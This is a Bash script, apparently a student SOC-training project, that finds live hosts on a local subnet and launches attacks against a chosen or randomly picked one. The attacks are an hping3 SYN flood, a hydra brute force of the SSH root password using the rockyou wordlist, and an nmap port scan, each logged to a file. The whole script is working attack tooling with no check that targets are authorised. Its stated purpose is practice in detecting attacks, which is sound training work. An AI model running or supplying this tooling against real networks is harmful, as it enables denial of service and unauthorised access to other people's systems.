#!/bin/bash

# name: kosay riahi
# student code: s20
# program code: nx220
# lecturer: michael
# project: soc analyst project: checker
# date: june 2025

log_path="/var/log/checker.log"

check_tool() {
    if ! command -v "$1" &>/dev/null; then
        echo "error: $1 not found. exiting." >&2
        exit 1
    fi
}

# בפונקציה זו אני בודק אם הכלים הנחוצים מותקנים
for tool in nmap hping3 hydra; do
    check_tool "$tool"
done

function show_banner() {
    echo "=== checker: soc attack simulation ==="
}

function list_ips() {
    echo "[*] scanning for active ips..."
    nmap -sn 192.168.1.0/24 | grep "nmap scan report" | awk '{print $5}'
}

function attack_syn_flood() {
    echo "[*] performing syn flood using hping3 (10000 packets) against $1..."
    hping3 -S -p 80 --count 10000 --fast "$1" > /dev/null 2>&1
    echo "[*] syn flood completed."
}

function attack_bruteforce_ssh() {
    echo "[*] performing ssh bruteforce using hydra..."
    hydra -l root -P /usr/share/wordlists/rockyou.txt ssh://"$1"
}

function attack_port_scan() {
    echo "[*] performing port scan using nmap..."
    nmap -Pn "$1"
}

function log_attack() {
    echo "$(date) | attack: $1 | target: $2" >> "$log_path"
}

function menu() {
    ips=($(list_ips))

    echo -e "\navailable ips:"
    for ip in "${ips[@]}"; do echo "$ip"; done

    echo -e "\nselect attack type:"
    echo "1) syn flood - sends many SYN packets to overload the target"
    echo "2) ssh bruteforce - tries to guess the root password using SSH"
    echo "3) port scan - checks which ports are open on the target"
    echo "4) random attack - picks one of the above attacks at random"
    read -p "enter your choice [1-4]: " atk

    if [[ $atk -lt 1 || $atk -gt 4 ]]; then
        echo "invalid choice. exiting."
        exit 1
    fi

    read -p "enter target ip (or press enter to choose random): " target
    if [[ -z "$target" ]]; then
        target=${ips[$RANDOM % ${#ips[@]}]}
        echo "random target selected: $target"
    fi

    case $atk in
        1) attack_syn_flood "$target"; log_attack "syn flood" "$target" ;;
        2) attack_bruteforce_ssh "$target"; log_attack "ssh bruteforce" "$target" ;;
        3) attack_port_scan "$target"; log_attack "port scan" "$target" ;;
        4)
            atk_rand_func=$((1 + RANDOM % 3))
            if [[ $atk_rand_func -eq 1 ]]; then
                attack_syn_flood "$target"; log_attack "syn flood" "$target"
            elif [[ $atk_rand_func -eq 2 ]]; then
                attack_bruteforce_ssh "$target"; log_attack "ssh bruteforce" "$target"
            elif [[ $atk_rand_func -eq 3 ]]; then
                attack_port_scan "$target"; log_attack "port scan" "$target"
            fi
        ;;
    esac

    echo "[*] attack completed and logged to $log_path"
}

show_banner
menu
